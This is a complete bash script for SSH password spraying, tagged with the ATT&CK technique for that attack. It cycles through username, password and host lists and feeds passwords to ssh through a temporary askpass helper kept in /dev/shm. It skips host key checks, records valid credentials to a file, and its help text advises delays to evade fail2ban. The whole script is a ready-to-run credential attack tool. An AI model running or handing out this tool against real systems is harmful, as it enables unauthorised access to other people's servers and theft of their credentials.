#!/usr/bin/env bash
# ATT&CK: T1110.003 - Brute Force: Password Spraying
set -euo pipefail

GREEN='\e[32m'; YELLOW='\e[33m'; RED='\e[31m'; RESET='\e[0m'

USER=""
USER_FILE=""
PASS=""
PASS_FILE=""
HOST_FILE=""
DELAY=0
TIMEOUT=5
OUTPUT=""
SSH_LAST_ERR=""
ASKPASS_SCRIPT=""

usage() {
    cat >&2 <<EOF
Usage: $(basename "$0") [options]

SSH password spray using SSH_ASKPASS — no sshpass required.

Targeting (at least one -l/-L and one -p/-P required):
  -l <user>     Single username
  -L <file>     Username file (one per line)
  -p <pass>     Single password
  -P <file>     Password file (one per line)
  -H <file>     Host file — required (one host/IP per line)

Options:
  -d <seconds>  Delay between attempts (default: 0 — use ≥30s in production)
  -t <seconds>  SSH connect timeout (default: 5)
  -o <file>     Append valid credentials to file
  -h            Show this help

Examples:
  $(basename "$0") -l root -P passwords.txt -H hosts.txt
  $(basename "$0") -l admin -p Summer2024! -H hosts.txt -d 30
  $(basename "$0") -L users.txt -P pass.txt -H hosts.txt -d 10 -o creds.txt

How it works (SSH_ASKPASS):
  A temporary script is written to /dev/shm (in-memory) that echoes the password.
  SSH reads it when DISPLAY is set and no controlling TTY is present (via setsid).
  This avoids sshpass, expect, and any non-default tools.
EOF
    exit 1
}

while getopts ":l:L:p:P:H:d:t:o:h" opt; do
    case $opt in
        l) USER=$OPTARG ;;
        L) USER_FILE=$OPTARG ;;
        p) PASS=$OPTARG ;;
        P) PASS_FILE=$OPTARG ;;
        H) HOST_FILE=$OPTARG ;;
        d) DELAY=$OPTARG ;;
        t) TIMEOUT=$OPTARG ;;
        o) OUTPUT=$OPTARG ;;
        h) usage ;;
        :) echo -e "${RED}[-] Option -$OPTARG requires an argument${RESET}" >&2; usage ;;
        \?) echo -e "${RED}[-] Unknown option: -$OPTARG${RESET}" >&2; usage ;;
    esac
done

# Validate required arguments
[[ -z "$HOST_FILE" ]]                   && { echo -e "${RED}[-] -H <hostfile> required${RESET}" >&2; usage; }
[[ -z "$USER" && -z "$USER_FILE" ]]     && { echo -e "${RED}[-] Specify -l or -L${RESET}" >&2; usage; }
[[ -z "$PASS" && -z "$PASS_FILE" ]]     && { echo -e "${RED}[-] Specify -p or -P${RESET}" >&2; usage; }
[[ -f "$HOST_FILE" ]]                   || { echo -e "${RED}[-] Host file not found: $HOST_FILE${RESET}" >&2; exit 2; }
[[ -n "$USER_FILE" && ! -f "$USER_FILE" ]] && { echo -e "${RED}[-] User file not found: $USER_FILE${RESET}" >&2; exit 2; }
[[ -n "$PASS_FILE" && ! -f "$PASS_FILE" ]] && { echo -e "${RED}[-] Password file not found: $PASS_FILE${RESET}" >&2; exit 2; }

# ── SSH_ASKPASS setup ─────────────────────────────────────────────────────────
# Use /dev/shm (in-memory) to avoid disk write; fall back to /tmp
if [[ -d /dev/shm ]]; then
    ASKPASS_SCRIPT=$(mktemp /dev/shm/.ssh_askXXXXXX)
else
    ASKPASS_SCRIPT=$(mktemp /tmp/.ssh_askXXXXXX)
fi
chmod 700 "$ASKPASS_SCRIPT"

cleanup() {
    rm -f "$ASKPASS_SCRIPT"
}
trap cleanup EXIT INT TERM

set_password() {
    local pw=$1
    # Write the askpass helper with the current password
    printf '#!/bin/sh\nprintf "%%s" "%s"\n' "$pw" > "$ASKPASS_SCRIPT"
}

# ── Port pre-check ─────────────────────────────────────────────────────────────
port_open() {
    timeout 1 bash -c "echo > /dev/tcp/$1/22" 2>/dev/null
}

# ── Attempt single SSH login ───────────────────────────────────────────────────
try_ssh() {
    local user=$1 pass=$2 host=$3
    set_password "$pass"

    local rc=0
    # stderr → SSH_LAST_ERR (global); stdout discarded.
    # 2>&1 1>/dev/null: primero stderr apunta al pipe de $(), luego stdout a /dev/null.
    SSH_LAST_ERR=$(SSH_ASKPASS="$ASKPASS_SCRIPT" \
        SSH_ASKPASS_REQUIRE=force \
        DISPLAY=:0 \
        setsid ssh \
            -o BatchMode=no \
            -o StrictHostKeyChecking=no \
            -o PasswordAuthentication=yes \
            -o PubkeyAuthentication=no \
            -o PreferredAuthentications=password \
            -o ConnectTimeout="$TIMEOUT" \
            -o NumberOfPasswordPrompts=1 \
            -o LogLevel=ERROR \
            "$user@$host" exit 2>&1 1>/dev/null) || rc=$?
    return $rc
}

# ¿SSH_LAST_ERR contiene un error de red/conexión? (no un "Permission denied").
# Llamar solo cuando rc=255: distingue fallo de autenticación de caída de red.
ssh_connection_error() {
    [[ -n "$SSH_LAST_ERR" ]] || return 1
    echo "$SSH_LAST_ERR" | grep -qiE \
        'refused|timed out|No route|unreachable|closed by remote|kex_exchange|Too many auth' \
        || return 1
    return 0
}

# ── Build user and password lists ─────────────────────────────────────────────
mapfile -t USERS < <(
    if [[ -n "$USER" ]]; then echo "$USER"
    else cat "$USER_FILE"; fi
)
mapfile -t PASSWORDS < <(
    if [[ -n "$PASS" ]]; then echo "$PASS"
    else cat "$PASS_FILE"; fi
)
mapfile -t HOSTS < <(cat "$HOST_FILE")

TOTAL_HOSTS=${#HOSTS[@]}
TOTAL_USERS=${#USERS[@]}
TOTAL_PASSES=${#PASSWORDS[@]}

echo -e "${YELLOW}[*] SSH spray — ${TOTAL_USERS} user(s) × ${TOTAL_PASSES} password(s) × ${TOTAL_HOSTS} host(s)${RESET}"
[[ "$DELAY" -eq 0 ]] && echo -e "${YELLOW}[!] No delay — use -d 30+ in production to avoid fail2ban${RESET}"
echo ""

FOUND=0

for host in "${HOSTS[@]}"; do
    [[ -z "$host" ]] && continue

    # Port pre-check
    if ! port_open "$host"; then
        echo -e "${YELLOW}[*] $host: port 22 closed — skipping${RESET}"
        continue
    fi

    echo -e "${YELLOW}[*] Spraying: $host${RESET}"
    local_break=false

    for user in "${USERS[@]}"; do
        [[ -z "$user" ]] && continue

        for pass in "${PASSWORDS[@]}"; do
            [[ -z "$pass" ]] && continue

            printf "\r    Trying %-20s : %-30s" "$user" "$pass"

            rc=0
            try_ssh "$user" "$pass" "$host" || rc=$?

            if [[ "$rc" -eq 0 ]]; then
                printf "\r%-70s\r" ""
                echo -e "${GREEN}[+] VALID: $user : $pass @ $host${RESET}"
                FOUND=$((FOUND + 1))
                if [[ -n "$OUTPUT" ]]; then
                    echo "$user:$pass@$host" >> "$OUTPUT"
                fi
                local_break=true
                break 2  # Move to next host after first hit per host
            elif [[ "$rc" -eq 255 ]] && ssh_connection_error; then
                # Error de red/conexión (no fallo de auth) — saltar el host
                printf "\r%-70s\r" ""
                echo -e "${YELLOW}[*] $host: connection error — skipping remaining attempts${RESET}"
                local_break=true
                break 2
            fi

            [[ "$DELAY" -gt 0 ]] && sleep "$DELAY"
        done

        $local_break && break
    done

    printf "\r%-70s\r" ""
done

echo ""
echo -e "${YELLOW}[*] Spray complete — $FOUND valid credential(s) found${RESET}"
[[ -n "$OUTPUT" && "$FOUND" -gt 0 ]] && echo -e "${YELLOW}[*] Results saved to $OUTPUT${RESET}"
